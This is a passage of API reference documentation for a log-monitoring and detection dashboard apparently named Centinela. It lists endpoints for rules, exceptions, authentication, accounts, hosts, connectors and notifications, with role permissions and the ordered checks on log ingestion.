| `GET /api/cases/:id/evidence` | every event of its alerts, once each and the first to happen first | — | NDJSON, a line as in the files of the archive (§8.8), `Content-Disposition: attachment`; the same bytes while its alerts are the same. Audited with its SHA-256 (`case.evidence`) |
| `GET /api/reports/week` | the summary of a week (S35, §7.5) | `week` (its Monday, `2026-12-14`), `timeZone` (IANA name), `lang` | `WeekReport`: `{ at, week, timeZone, from, to, alerts, cases, rules, moreRules, watched, exceptions, pending }`; `pending`, what waits now, is null for a week that ended more than seven days ago |
| `GET /api/rules` | list rules | `q`, `level`, `technique`, `origin`, `supported`, `enabled`, `waiting`, `cursor`, `limit` | page of `RuleMeta & { matches: number, waiting: boolean }`; `waiting`: nothing that it looks at arrives (S29, §5.11) |
| `GET /api/rules/:id` | rule detail | — | `{ rule: RuleMeta, source: string, waiting: boolean, own }` (YAML text). `own` is null for one of the repository; for one of the dashboard, `{ version, createdBy, createdAt, changedBy, changedAt }` (S30) |
| `PATCH /api/rules/:id` | enable or disable; the level of its alerts (S26, §5.9) | body `{ enabled?, level? }`, one of them at least; `level: null` gives back the one of its author | `RuleMeta` |
| `GET /api/rules/new` | the text to begin a rule with (S30, §5.12) | `from` (a rule to copy) or `event` (one that it has to match), not both; `language` (`en`, the default, or `es`), for its comments | `{ source }`; `404` when the rule or the event is not there |
| `POST /api/rules/check` | what is wrong with a text, and what it would do (S30) | body `{ source, id? }`; `id` when it is another text for that rule | `{ problems: [{ severity, code, detail, suggestion, line }], rule: RuleMeta, logs: { arrive, feeds }, silences: [{ id, title }], fields }`; `rule` and `logs` null while there is an error |
| `POST /api/rules/try` | what a text would find; keeps nothing (S30) | body `{ source, id?, with }`; `with` is `{ kind: 'recent' }`, `{ kind: 'event', id }` or `{ kind: 'line', source, text }` | `{ hours, matched, times, examples: [{ event, matched, otherLogs, parts }] }`, five at most; `400` when the text has an error other than having no title, or the line cannot be read (`with.text`) |
| `POST /api/rules` | keep a new rule, off (S30) | body `{ source }`, 60,000 characters at most; `400` with each error (`line 7: modifier (contain)`), `409` below | `201 RuleMeta` |
| `PUT /api/rules/:id` | another text for a rule of the dashboard (S30) | body `{ source, version }`, the version that was being changed; `409` below | `RuleMeta` |
| `DELETE /api/rules/:id` | delete a rule of the dashboard (S30) | `409` below | `204` |
| `GET /api/rules/:id/versions` | the texts that a rule of the dashboard has had (S30) | — | `{ items: [{ version, source, writtenBy, writtenAt }] }`, the newest first; `source` null when it was deleted then |
| `GET /api/stats/overview` | dashboard numbers | `from`, `to`, `bucket` (`5m`, `1h`, `1d`), `utcOffset` (the reader's minutes ahead of UTC, 0 by default: a day begins at their midnight) | `{ events, alerts: { total, byLevel, byStatus }, eventsOverTime, alertsOverTime, topSourceIps, topUsers, topRules }` |
| `GET /api/attack` | ATT&CK matrix data | `from`, `to` | `{ tactics: [{ id, shortname, name, techniques: [{ id, name, url, rules, waiting, alerts }] }] }`; `waiting`: those of `rules` that have nothing to look at (S29) |
| `GET /api/coverage` | what the rules have to look at, and what to connect (S29, §5.11) | — | `{ rules: { enabled, waiting }, techniques: { withRules, seen }, feeds: [{ feed, rules, waiting, techniques, arrives, machines: { sending, without }, missing: [{ logsource, rules }] }], unknown }`, the feeds that more rules wait for first |
| `GET /api/stream` | live changes (SSE) | — | events `alert.created`, `alert.updated`, `case.changed` (S33), `ping` |
| `GET /api/rules/:id/playbook` | content pack (S7) | `lang` (`en` default, `es`) | `PlaybookResponse`: `{ ruleId, lang, playbook: { summary, whatItDetects, whyItMatters, triageSteps, falsePositives, responseSteps, severityRationale }, rule: { title, author, url, license }, generated: { tool, model, at, review, notice }, ruleChanged }`, where `ruleChanged` is the day on which the rule changed, when it looks for something else, or is of another level, than the rule that the playbook was read with (`content/read-with.json`, S60), and null otherwise. Of a playbook that has no mark there it is the rule's `modified` when it is after `generated.at` (S31); `404` when the rule is unknown or has no playbook |
| `GET /api/playbooks/in-short` | what some rules alert of, in a sentence each (S54) | `rules` (their ids with commas, 100 at most), `lang` (`en` default, `es`) | `{ items: [{ ruleId, text }] }`, the first sentence of the playbook of those that have one |
| `GET /api/rules/:id/hunt` | the last time the rule was run over the stored events (S21, §5.7) | — | `{ hunt: Hunt }`, null when it never was |
| `POST /api/rules/:id/hunt` | run it | body `{ from, to, utcOffset? }`, at most 400 days; `409` when another one is running or the engine cannot run the rule | `201` with `{ hunt }` |
| `POST /api/rules/:id/hunt/stop` | stop it, and keep what it found | — | `{ hunt }` |
| `GET /api/exceptions` | exceptions (S26, §5.9) | `ruleId` (its own and those for every rule), `state` (`active`, the default, or `past`: 200 at most, whether they expired or somebody ended them) | `{ items: RuleException[] }`: of those in force, the first to end goes first; of the others, the last that ended |
| `POST /api/exceptions` | write one | body `{ ruleId, conditions: [{ field, kind, values }], reason, days, closeOpen?, closeAs?, alertId? }`, where `alertId` is the alert that it is written from and `closeAs` what the open ones that it closes are, `false_positive` or `benign`; `400` when its rule cannot have it or a field is not one that the events of a correlation have in common, `409` past the 500 in force | `201 { exception: RuleException, closed: number }` |
| `POST /api/exceptions/reach` | what it would have done in the last 30 days; changes nothing | body `{ ruleId, conditions, alertId? }` | `{ alerts, looked, covered, partly: { alerts, events, kept }, own, open }` |
| `PATCH /api/exceptions/:id` | another reason, or some days more from now | body `{ reason?, days? }`; `409` when somebody ended it | `RuleException` |
| `POST /api/exceptions/:id/end` | end it now | — | `RuleException`; the same when it was ended already |
| `GET /api/noise` | the rules with the most alerts (S26, §5.9) | `days` (`7`, `30`, the default, or `90`) | `{ days, from, alerts, rules: NoiseRule[] }` |
| `GET /api/archive` | days in the archive (S22, §8.8) | `from`, `to` (UTC days, both included) | `ArchiveResponse`: `{ enabled, problem, days: [{ day, events, bytes, storedBytes, state, until, problem }] }`. `state` is `archived`, `waiting`, `restoring`, `restored` or `failed`. `problem` is `missing`, `changed`, `unreadable`, `no_space`, `denied` or `error`: outside, why days that should leave are still in the database; in a day, why it could not be brought back |
| `POST /api/archive/restore` | bring days back | body `{ from, to, keepDays }`, at most 400 days, to stay 1 to 365; `404` when the archive has none of them, `409` when the server keeps no archive | `202` with `ArchiveResponse` |
| `POST /api/archive/release` | let them go before their time, or stop them from coming | body `{ from, to }` | `ArchiveResponse` |
| `POST /api/auth/login`, `POST /api/auth/logout`, `GET /api/auth/me` | session auth (S6) | login body `{ username, password, code? }`; `401` says in the `path` of its errors when it is the code that is missing or not right (S32, §12.1) | `SessionInfo` (`204` for logout): the account, its role and what it has to do first |
| `POST /api/auth/login/passkey/challenge` | what a passkey has to sign (S40, §12.3) | — | `{ challenge }`, good once and for five minutes |
| `POST /api/auth/login/passkey` | sign in with it | body `{ credentialId, clientData, authenticatorData, signature }`, in base64url; `401` says in the `path` of its errors why: `passkey-unknown`, `passkey-late`, `passkey-wrong` or `passkey-copied` | `SessionInfo` |
| `GET /api/auth/login/provider` | sends the browser to the provider of the organization (S40, §12.4) | `next`, a page of the dashboard | `303` to the provider, or to `/login?problem=failed` when it does not answer; `404`, as the others, without one in the configuration |
| `GET /api/auth/login/provider/return` | where the provider sends it back | `state`, `code`, `error`, as OpenID Connect has them | `303` to `next`, signed in; to `/login?step=code` when the second factor is missing; or to `/login` or `/account` with `problem`: `cancelled`, `failed`, `late`, `unlinked`, `taken` or `wait` |
| `POST /api/auth/login/provider/code` | the second factor of whoever came back | body `{ code }`; `401` as in the sign-in, or `provider-late` | `SessionInfo` |
| `GET /api/auth/setup` | what the sign-in page has to know: whether nobody can enter yet (S43, §12.1), whether somebody has a passkey, and the name of the provider or null | — | `{ needed, passkeys, provider }` |
| `POST /api/auth/setup` | create the first administrator, and sign in | body `{ code, username, name?, password }`; `403` when the code is not the one of `SETUP_CODE`, counted like a wrong password, and `409` once there is an administrator | `201 SessionInfo` |
| `POST /api/auth/password` | another password for one's own account (S32) | body `{ current, password }`; `400` with why it is not taken, `409` for the account of the configuration | `SessionInfo`, of a new session |
| `POST /api/auth/second-factor/draft` | a secret for an authenticator app; keeps nothing (S32) | body `{ password, code? }`, with a code of the one that there is when it takes its place | `{ secret, uri, draft }` |
| `POST /api/auth/second-factor` | turn the second factor on, or change the phone | body `{ draft, code }` | `{ codes }`, ten recovery codes, once |
| `POST /api/auth/second-factor/off` | turn it off | body `{ password, code }`; `409` where the configuration asks for it | `204` |
| `POST /api/auth/recovery-codes` | other recovery codes in the place of those of before | body `{ password, code }` | `{ codes }` |
| `GET /api/auth/passkeys` | one's own passkeys (S40, §12.3) | — | `{ items: Passkey[] }`, the newest first |
| `POST /api/auth/passkeys/draft` | what the browser needs to make one; keeps nothing | body `{ password, code? }`; the code for accounts with the second factor | `{ challenge, user, exclude }` |
| `POST /api/auth/passkeys` | keep the one that the browser made | body `{ name, credentialId, clientData, authenticatorData, publicKey, algorithm }`; `400` when it is not right or came late, `409` past 10 | `201 Passkey` |
| `DELETE /api/auth/passkeys/:id` | remove one | — | `204` |
| `GET /api/auth/provider` | with whom of the provider one's own account opens (S40, §12.4) | — | `{ provider: { name, linked } }`, null without one in the configuration |
| `POST /api/auth/provider/link` | connect it | body `{ password, code? }`; `502` when the provider does not answer | `{ url }`, where the browser goes |
| `DELETE /api/auth/provider` | disconnect it | — | `204` |
| `GET /api/auth/sessions` | where one's own account is open (S40) | — | `{ items: OwnSession[] }`, the one that asks first |
| `POST /api/auth/sessions/:id/end` | end one of them, with its live alerts | — | `204` |
| `POST /api/auth/sessions/end-others` | end all but the one that asks | — | `{ ended }`, how many there were |
| `GET /api/auth/keys` | the keys of one's own programs (S41, §12.2) | — | `{ items: ApiKey[] }`: those that work and those that ended in the last 30 days, never their secrets |
| `POST /api/auth/keys` | make one | body `{ password, code?, name, role: 'viewer' or 'analyst', days: 30, 90, 180 or 365 }`; the code for accounts with the second factor; `403` for more than the role of the account, `409` past 10 that work | `201 { key: ApiKey, secret }` (secret shown once) |
| `POST /api/auth/keys/:id/revoke` | end one of one's own | — | `ApiKey` |
| `GET /api/accounts` | the accounts of the people who use the dashboard (S32) | — | `{ items: Account[] }`, those that are disabled last |
| `POST /api/accounts` | a new account | body `{ username, name?, role }`; `409` for a user name taken, whatever its capitals, or past 200 | `201 { account, temporaryPassword }` (the password shown once, good for a week) |
| `PATCH /api/accounts/:id` | another name, another role, disabled or enabled again; takes effect at once | body `{ name?, role?, disabled? }`; `409` for the role of one's own account or of the one of the configuration, and for the last administrator who can enter (S43) | `Account` |
| `POST /api/accounts/:id/password` | another temporary password | `409` for one's own account or the one of the configuration | `{ account, temporaryPassword }` |
| `POST /api/accounts/:id/second-factor/off` | for whoever lost the phone and the codes | `409` for one's own | `Account` |
| `GET /api/keys` | the keys of everybody's programs (S41) | — | `{ items: ApiKey[] }` (newest 500) |
| `POST /api/keys/:id/revoke` | end one, whoever made it | — | `ApiKey` |
| `GET /api/tokens` | ingest tokens (S6) | — | `{ items: IngestToken[] }` (every active one, at most 1,000, and the last 200 that were revoked, S48; never secrets) |
| `POST /api/tokens` | create an ingest token (S6) | body `{ label, sources?, hosts? }` (scope, S11) | `201 { token: IngestToken, secret }` (secret shown once) |
| `POST /api/tokens/:id/revoke` | revoke an ingest token (S6) | — | `IngestToken` |
| `GET /api/audit` | audit log (S6) | `action`, `cursor`, `limit` | page of `AuditEntry` |
| `GET /api/audit/check` | whether it and the history of the cases are as they were written (S41, §8.19), as of the last time that somebody looked | — | `RecordCheck`: `{ at, entries, since, found, total, otherSecret }`; `found` has the first 20 things that are not |
| `POST /api/audit/check` | look at all of it again now (S41) | — | `RecordCheck` |
| `POST /api/audit/accept` | take note of what was found (S41): it is not said again, and the audit log has it | body `{ reason }`; `409` when there is nothing, or more than 5,000 things | `RecordCheck` |
| `GET /api/hosts` | hosts (S14, §8.3) | — | `{ items: HostSummary[] }` (at most 1,000, by name) |
| `PATCH /api/hosts/:name` | state a host's limit or note (S14) | body `{ silentAfterSeconds?: 60 to 31,536,000 or null, note?: ≤ 1,000 characters or null }`; `404` for a host Centinela does not know | `HostSummary` |
| `GET /api/hosts/:name/unread` | what a host sent that nobody could read (S59, §8.24) | — ; no items for a host that Centinela does not know | `{ items: [{ source, reason, lines, firstAt, lastAt, samples: [{ at, text, cut }] }] }`, the last ones first, 50 at most |
| `DELETE /api/hosts/:name` | take out a host that was added and never sent anything, and revoke the tokens made for it that nobody used (S54) | `404` for a host Centinela does not know, `409` for one that sent something | `204` |
| `POST /api/hosts/:name/retire` | a host is not going to send any more (S67, §8.3): the tokens that are only its own are revoked, it goes from the devices, and it is never silent | `404` for a host Centinela does not know, `409` for one that never sent anything | `{ host: HostSummary, revoked, stillAllowed: [{ by: 'token', 'environment' or 'connector', label }] }`, with what could still send in its name |
| `POST /api/hosts` | add a host with Fluent Bit (S14, §2.5) | body `{ name, system: 'linux' or 'windows', sources (those of the system; on Linux the auth log or the journal, not both, S14b), channels? (Windows: `security`, `system`, `powershell`, `defender`, `sysmon`), paths? (Linux: where each web log is, `{ nginx_access?: string[], ... }`, S68), serverUrl, again?: true (the tokens made for it before and never used are revoked, S54) }`; `503` with `authority` in the `path` of its errors when the file of `HTTPS_CA_FILE` cannot be read | `201 { host: HostSummary, token: IngestToken, secret, config: { filename, text }, authority: { filename, text, fingerprint } or null }` (secret shown once, inside the configuration too; `authority` is the certificate that the host needs to know this server, S43) |
| `GET /api/devices` | the devices that send syslog (S65, §8.25) | — | `{ items: Device[], collector: { on, working, lastSeenAt, port, refused: [{ address, lastSeenAt, docker? }], unheard } }`, by name; `on` is whether the installation has a collector, `working` whether it asked in the last minute, `lastSeenAt` when it did, since this server started, `refused` who else sends, with `docker` for the address of Docker itself, and `unheard` the names of those that the collector cannot listen to (S78) |
| `POST /api/devices` | take syslog from one more | body `{ name, address, kind: 'fortigate', 'mikrotik', 'linux' or 'other', timezone }`; `409` with `name` or `address` in the `path` of its errors when another device has it, and past 200 | `201 Device` |
| `PATCH /api/devices/:name` | it sends from another address, or is something else | body `{ address?, kind?, timezone? }`; `404`; `409` as above | `Device` |
| `DELETE /api/devices/:name` | take no more from it; what it sent stays | `404` | `204` |
| `GET /api/entities` | who the alerts are about, with their points of risk (S28, §7.2) | `kind` (`host`, the default, `user` or `address`), `q` (part of the name, the owner or the note), `show` (`risk`, the default, or `all`: the inventory too), `offset`, `limit` (50, at most 200) | `EntityList`: `{ items: Entity[], total, atRisk: { host, user, address }, full, countries }`, those with more points first |
| `GET /api/entities/:kind/:name` | one of them, also when nothing is known of it | — | `EntityDetail`: `{ entity, reasons, alerts, countries, threats }`; `reasons` are the parts of the sum, `alerts` the newest 100 that are counted, and `threats` the lists that have the address (§5.13) |
| `PATCH /api/entities/:kind/:name` | what the organization says of it | body `{ importance?, owner?, note? }`; `400` for an account that every machine has, `409` past 20,000 names | `Entity` |
| `GET /api/inventory` | the inventory as a file (§8.11) | — | CSV |
| `POST /api/inventory` | put one in, or say what it would change | body `{ text, apply }`, 8 MB at most | `InventoryResult`: `{ added, changed, same, wrong, problems, applied }`; with a row that cannot be used nothing is applied |
| `GET /api/indicators/lists` | the lists of threat indicators (S27, §5.13), with what each one found and how the look at what is stored goes | — | `{ items: IndicatorList[] }` |
| `POST /api/indicators/lists` | a new list, with nothing in it | body `{ name, origin?, terms?, days? }`; `409` when another has the name | `IndicatorList` |
| `PATCH /api/indicators/lists/:id` | what is said of it, and whether it is on | body `{ name?, origin?, terms?, days?, enabled? }` | `IndicatorList` |
| `DELETE /api/indicators/lists/:id` | delete it | — | `204` |
| `POST /api/indicators/lists/:id/file` | bring what it has, or say what it would change | body: text, 150 MB at most; `mode` (`replace`, the default, or `add`), `apply` (`false` by default) | `IndicatorFileResult`: `{ found, added, removed, problems, applied }`; the lines that cannot be used are counted and left out |
| `GET /api/indicators/lists/:id/indicators` | what it has, by name | `q` (how it begins), `kind`, `offset`, `limit` (50, at most 100) | `{ items: Indicator[], total }` |
| `GET /api/connectors` | connectors (S17, §2.6) | — | `{ items: ConnectorSummary[], unreadable: UnreadableConnector[], available }` (at most 20, by name; `unreadable`: stored connectors this version cannot read, as `{ id, name, kind, updatedAt }`; `available` false without `CONNECTOR_SECRET_KEY`; never credentials) |
| `POST /api/connectors` | add a connector (S17) | body `{ kind: 'm365', name, settings: { tenantId, clientId, contentTypes, domains, pollSeconds? }, credentials: { clientSecret } }`; `409` for a name taken or a twenty-first connector; `503` without `CONNECTOR_SECRET_KEY` | `201 ConnectorSummary` |
| `PATCH /api/connectors/:id` | turn it on or off, change its settings, replace its secret (S17) | body `{ enabled?, settings?, credentials? }`; the name cannot change; `503` for credentials without `CONNECTOR_SECRET_KEY` | `ConnectorSummary` |
| `DELETE /api/connectors/:id` | remove a connector (S17); its events stay | — | `204` |
| `POST /api/connectors/:id/test` | ask the source for a token and its subscriptions with the stored credentials (S17); changes nothing; `409` while a test of it runs | — | `ConnectorTestResult`: `{ ok, error, subscriptions, checkedAt }` |
| `GET /api/destinations` | the destinations of the notifications (S34, §7.4) and how each one goes | — | `{ items: Destination[], unreadable }`, by name; `unreadable` counts those that this version cannot read; never what is used to send |
| `POST /api/destinations` | a new one | body `{ kind, name, language, rules: { level, hours, cases, summaryAt, timeZone }, dashboardUrl, settings, credentials }`, with the settings and the credentials of its kind; `409` for a name taken or a twenty-first one | `201 { destination, signingSecret }` (`signingSecret` only for a webhook, shown once) |
| `PATCH /api/destinations/:id` | change it, or turn it on or off | body `{ kind, name?, enabled?, language?, rules?, dashboardUrl?, settings?, credentials? }`; `kind` is the one that it has; without `credentials` it keeps its own | `{ destination, signingSecret }` (a key only when it had none that can be read) |
| `DELETE /api/destinations/:id` | delete it, with what waits for it | — | `204` |
| `POST /api/destinations/:id/test` | send a message of trial now | `409` while another one goes out | `{ ok, error }` |
| `GET /api/destinations/:id/messages` | its last 20 messages, the newest first | — | `{ items: { id, title, createdAt, sentAt }[] }` |
| `GET /api/actions` | the actions that can be asked for in a case (S36, §7.6) | — | `{ items: Action[] }`, by name; never their address, only its host |
| `POST /api/actions` | a new one | body `{ name, description, target, approvers, credentials: { url } }`; `409` for a name taken or a thirty-first one | `201 { action, signingSecret }`, the key shown once |
| `PATCH /api/actions/:id` | change it, or turn it on or off; what was asked for before can no longer be approved | the same, each of them optional, and `enabled` | `{ action, signingSecret }` (a key only when it had none that can be read) |
| `DELETE /api/actions/:id` | delete it; the cases keep what was done | — | `204` |
| `POST /api/actions/:id/test` | send a message of type `test` now, which asks for nothing | `409` while another one goes out | `{ ok, error }` |

**Who may do what (S32, §12.1).** Each role can do all that the one before it can. A request that needs more is answered `403` with `role` in the `path` of its errors, before its body is read. The server does not start with a route that says nothing of its role, and a test compares this table with the routes and tries each one with each role.

| Role | What it adds | Endpoints |
| --- | --- | --- |
| `viewer` | sees what the analysts work with, and changes nothing | every `GET` that is not below |
| `analyst` | works with alerts and rules, and takes events in and out | `PATCH /api/alerts/:id`, `POST /api/alerts/bulk`, `POST /api/cases`, `PATCH /api/cases/:id`, `POST /api/cases/:id/alerts`, `POST /api/cases/:id/alerts/remove`, `POST /api/cases/:id/comments`, `POST /api/cases/:id/close`, `POST /api/cases/:id/reopen`, `GET /api/cases/:id/summary`, `POST /api/cases/:id/summary`, `GET /api/cases/:id/evidence`, `POST /api/cases/:id/tasks`, `PATCH /api/cases/:id/tasks/:taskId`, `POST /api/cases/:id/runs`, `POST /api/cases/:id/runs/:runId/approve`, `POST /api/cases/:id/runs/:runId/reject`, `POST /api/searches`, `DELETE /api/searches/:id`, `GET /api/events/export`, `POST /api/ingest/upload`, `POST /api/ingest/recognize`, `POST /api/archive/restore`, `POST /api/archive/release`, `GET /api/rules/new`, `POST /api/rules/check`, `POST /api/rules/try`, `POST /api/rules`, `PATCH /api/rules/:id`, `PUT /api/rules/:id`, `DELETE /api/rules/:id`, `POST /api/rules/:id/hunt`, `POST /api/rules/:id/hunt/stop`, `POST /api/exceptions`, `POST /api/exceptions/reach`, `PATCH /api/exceptions/:id`, `POST /api/exceptions/:id/end`, `PATCH /api/entities/:kind/:name`, `GET /api/inventory`, `POST /api/inventory`, `POST /api/indicators/lists`, `PATCH /api/indicators/lists/:id`, `DELETE /api/indicators/lists/:id`, `POST /api/indicators/lists/:id/file` |
| `admin` | decides who enters and what is connected, and reads the audit log | `GET /api/accounts`, `POST /api/accounts`, `PATCH /api/accounts/:id`, `POST /api/accounts/:id/password`, `POST /api/accounts/:id/second-factor/off`, `GET /api/keys`, `POST /api/keys/:id/revoke`, `GET /api/tokens`, `POST /api/tokens`, `POST /api/tokens/:id/revoke`, `GET /api/audit`, `GET /api/audit/check`, `POST /api/audit/check`, `POST /api/audit/accept`, `POST /api/hosts`, `PATCH /api/hosts/:name`, `DELETE /api/hosts/:name`, `POST /api/hosts/:name/retire`, `POST /api/devices`, `PATCH /api/devices/:name`, `DELETE /api/devices/:name`, `POST /api/connectors`, `PATCH /api/connectors/:id`, `DELETE /api/connectors/:id`, `POST /api/connectors/:id/test`, `POST /api/destinations`, `PATCH /api/destinations/:id`, `DELETE /api/destinations/:id`, `POST /api/destinations/:id/test`, `POST /api/actions`, `PATCH /api/actions/:id`, `DELETE /api/actions/:id`, `POST /api/actions/:id/test` |

`GET /api/health`, `/api/auth/login` with what is under it, and `/api/auth/setup` need no session, `POST /api/ingest`, `POST /api/collector/devices` and `GET /api/metrics` need a token of their own, and the other `/api/auth/` endpoints are for one's own account, whatever its role.

Cases (S33, §7.3): the `409` of a change says why in the `path` of its errors, for the dashboard to put it in words: `in-other-case` (with the numbers of those cases in `message`), `too-many-alerts`, `closed`, `not-closed` or `owner` (an account that cannot have a case); of its tasks and actions (S36), `too-many-tasks`, `action-off`, `action-changed`, `asked-already`, `not-waiting` or `own-request`; and of its summary (S37), `other-facts`. When one of the alerts cannot be brought, none is. Each change is written in one transaction with its row in the audit log: `case.open`, `case.update`, `case.comment` (that somebody wrote, and how much, not what), `case.close` (with the alerts that it closed and the requests for an action that it said no to) and `case.reopen`, with the number of the case; `case.task`; `case.summary`, with the service, the model, whether it had what people wrote and the SHA-256 of what was sent; and of an action `action.ask`, `action.approve` and `action.reject`, with the run, its target and who asked for it, and `action.run`, of nobody, with what came of it.

Destinations (S34, §7.4): the `409` of a change says why in the `path` of its errors: `name-taken`, `too-many` or `other-kind`. The `error` of a test, and the one that a destination has while it fails, is a code and the status of the answer, never its text: `unreachable`, `certificate`, `refused`, `not_allowed`, `gone`, `busy`, `failing`, `unreadable` or `internal`. Each change is written in one transaction with its row in the audit log: `destination.create`, `destination.update` and `destination.delete`, with everything but what is used to send; `destination.test` says whether it went out.

Rules of the dashboard (S30, §5.12): the `409` of a change says why in the `path` of its errors, for the dashboard to put it in words: `not-own` (the rule is of the repository), `changed` (somebody else changed it meanwhile), `too-many` (there are 500), `too-long` (all of them together would pass 1,000,000 characters), `too-often` (what was kept in the last 24 hours would pass 10,000,000), or `breaks`, with one error for each rule that could not run any more and its title in `message`. Each change is written in one transaction with its row in the audit log: `rule.create`, `rule.edit` and `rule.delete`, with the title and the version.

Connectors (S17, §2.6): every route is behind the dashboard session, and changes behind CSRF too. `POST` validates the body, seals the credentials with the new connector's id, and in one transaction checks the bound of 20 and the name, inserts the row and records `connector.create` with the kind, name and settings; a name taken by a request at the same moment is `409` too. `PATCH` records `connector.update` with what changed, and `credentials: 'replaced'` for a new secret, never the secret; a different `tenantId` is `409` (S17-12), the name cannot be sent (`400`), and any change makes the connector due at once. `DELETE` records `connector.delete`; the events stay. A stored connector whose kind or settings this version cannot read is not among `items`: `GET` names it in `unreadable` with its id, name, kind as stored and last change, and nothing else of what is stored for it; `PATCH` and the test answer `409` for it, and `DELETE` removes it, by what names it and not through its settings (S17-R16). The test asks for a token and the subscriptions with the stored credentials and records nothing: its answer has `ok`, the error (`code`, a message in Centinela's words, the time) and the subscriptions enabled; a second test of the same connector while one runs is `409`. Without `CONNECTOR_SECRET_KEY`, `GET` answers with `available: false`, while `POST`, the test and a `PATCH` with credentials answer `503` with the reason; `PATCH` without credentials and `DELETE` still work. Validation errors name the field and never repeat the secret. The audit actions are `connector.create`, `connector.update` and `connector.delete`.

`POST /api/hosts` checks the server address before it stores anything (`400` with the error on `serverUrl`), then in one transaction declares the host, creates a token labelled `host <name>` scoped to the sources chosen and to the host's name alone, lower-cased (`web-01`, never `web-01.*`: a wider scope let one host's token write for another host whose name extends it, S14-R08), and records `host.create` and `token.create` in the audit log. Adding a host that exists gives it another token; the old one stays until it is revoked. `PATCH` records `host.update`; the alert detail answers `{ alert, rule, monitor, events }`, with `monitor` (`MonitorMeta`, §7.1) for a `system` alert and `rule` null.

Devices (S65, §8.25): each change is written in one transaction with its row in the audit log, `device.create`, `device.update` and `device.delete`, with the address and what the device is. The collector follows it in fifteen seconds at most.

**While the database cannot be used** (S46): any request that needs it is answered `503` with `Retry-After: 10`, whatever the reason: it is starting, its disk is full, it has no connection left or nobody can reach it (`db/away.ts`). A shipper keeps its events with a `503`, and there are some that drop what was answered with a `500`. That one is left for what nobody expected. Its `errors` name the path `database`, and with that the dashboard says that it is the database, also in the sign-in page, where the other `503` is a server that is busy checking passwords.

Since S6 every endpoint except `GET /api/health`, `POST /api/ingest`, `POST /api/collector/devices` and `GET /api/metrics` (bearer tokens), `/api/auth/login` with what is under it, and `/api/auth/setup` requires the dashboard session (`401` without it); state-changing requests also need the `X-CSRF-Token` header (`403` without it). See `docs/SECURITY.md`.

**`POST /api/ingest` in detail (S11).** One request carries one source and one host. The checks run in this order, and every one before the body answers without reading it:

1. Requests without a valid token are counted per client address. An address that sent `RATE_LIMIT_AUTH_PER_MINUTE` of them in its current minute is answered `429` with `Retry-After` until the minute ends, whatever token it then sends: otherwise a guesser past the limit could still find a token. A request counts from before its token is checked and takes its count back when the token is valid, so guesses sent at once cannot all be checked before any of them is counted; the cost is that more than that many requests from one address being checked at the same moment are refused too.
2. The bearer token: `INGEST_TOKEN` (constant-time comparison) or an active stored token (`401` otherwise).
3. The token's own budget, `RATE_LIMIT_INGEST_PER_MINUTE` per token (`INGEST_TOKEN` has one too): `429` with `Retry-After`. Many hosts behind one address no longer share a budget. A request is one of them once it is past checks 4 and 5 and is not of a log that is closed (check 9): what is refused there is answered without being counted (after-0.4.4 review, R05).
4. The query (`400`), the content type and its encoding (`415`): only `identity` and `gzip`.
5. The token's scope (§8.2): a `source` outside `allowed_sources` or a `host` outside `allowed_hosts` is `403`. A host entry is an exact name or a prefix ending in `*`, of letters, digits, `.`, `_`, `-` and `:` (the IPv6 address a device may name itself by in a collector's messages, S16-R16), compared without regard to ASCII case and as plain text: nothing a user types is ever compiled as a regex. A request without `host` is for `unknown`, which a token scoped to hosts does not allow.
6. Room (S41, §7.7): `503` with `Retry-After: 60` when only what is not for events is left in the disk, and `429` when the token brought all that it can in a day.
7. At most `INGEST_MAX_PENDING` requests past these checks are in progress at once (reading their body, waiting for the pipeline, which runs one batch at a time, or being processed); the next is `503` with `Retry-After: 5`. One token holds at most `INGEST_MAX_PENDING_PER_TOKEN` of those places; while there is room, its next request is `429` with `Retry-After: 5`, so a token that writes its bodies slowly cannot keep every place (S11-09). A request keeps its place until the server is done with it, also when its client leaves first: until its pipeline call settles, or until it fails or its body stops arriving before that. Fluent Bit retries both `429` and `503` when it sees fit (§2.5), and the collector waits for the time in `Retry-After`.
8. The body, read line by line as it comes and inflated on the way (`ingest/read-text.ts`, `ingest/body.ts`, S69). A line ends at a line feed, with or without a carriage return before it: a log with the line ends of Windows is the same log, also for the command that reads a file and for the page that says which log a file is. Until the unseen review (R11) the carriage return stayed in the line, and the parsers of auth.log, nginx and Apache refused every line of such a file. None is refused for being long, because how long it is, is not only up to who sends it and a shipper does not send again what gets a `4xx`. A line is read up to 4 MB, and then the next one; of a delivery 24 MB are taken, and 256 MB are read at most to get past a line without an end. The lines that do not fit are counted in `rejected` as `delivery too long`, with the number of the first of them. The answer goes once all of the request has come, also what nobody reads: before that it would close the connection of whoever does not keep it open, and they would send it all again (S86). What the requests in progress hold together has a bound too, 96 MB for all and 48 MB for each token: past it the request is answered as in check 7, and the rest of its body is read off the connection and discarded. An upload from the dashboard takes 5 MB, inflated, and answers `413` past them.
9. The pipeline, with the token's id as the stream's `tokenId` (§8.1). A parsed event that names its own host (a syslog header, Sysmon's `Computer`) outside the token's hosts is rejected with `host not allowed for this token` and counted in the answer and in the stream's `rejected`: the scope covers what the events say, not only what the request says. While nothing of that log is read, because lines of it left the server stuck (§7.9), the answer is `503`, with `Retry-After` of five minutes at most, since a new version opens the log before its hour ends. Its `errors` have `log-closed` in their `path` and the time when it is read again in `message`, also for a file that somebody uploads. The server is not behind, so it is not counted among those told to wait (§7.7). A delivery with a token is told so right after check 5, before any of it is read, and it takes none of the places of check 7: whoever sends that log asks again and again until it opens, with the token of its machine, and until the after-0.4.4 review (R05) the other logs of that machine, which have the same token, were the ones told to wait.

A rejected line is never stored, is counted in `rejected`, and the first 20 are listed with their line number and one of the server's fixed reasons, never text from the line. Besides a parser's own reason (`not a syslog line`, `invalid JSON`, ...): `host not allowed for this sender` (a message through the collector names a host outside its sender's `hosts`, §4.5), `host not allowed for this token`, `invalid timestamp`, `timestamp too far in the future` (§6.2), and `refused by the database: <class> (SQLSTATE <code>)` for an event PostgreSQL refuses for what it is (§2.3). A request with rejected lines still answers `200` and stores the others, so a shipper does not send it again. A `5xx` because a batch could not be stored means nothing of that batch was stored, and the shipper sends the request again. A batch is 1,000 lines: the collector never puts more in one request, so for it such a request stored nothing. A request of more lines whose later batch fails has its earlier batches stored, and sending it again stores those a second time, as before S16 (events are not deduplicated). Nothing after the store fails a request: when the stream's counters cannot be written at the end of a call, the request still answers `200` with its summary, the stream lacks that request's numbers, and the server logs the error (S16-R15).

NDJSON lines are read by what the source's parser takes (`Parser.input`, §4):

| JSON value | `line` source | `object` source |
| --- | --- | --- |
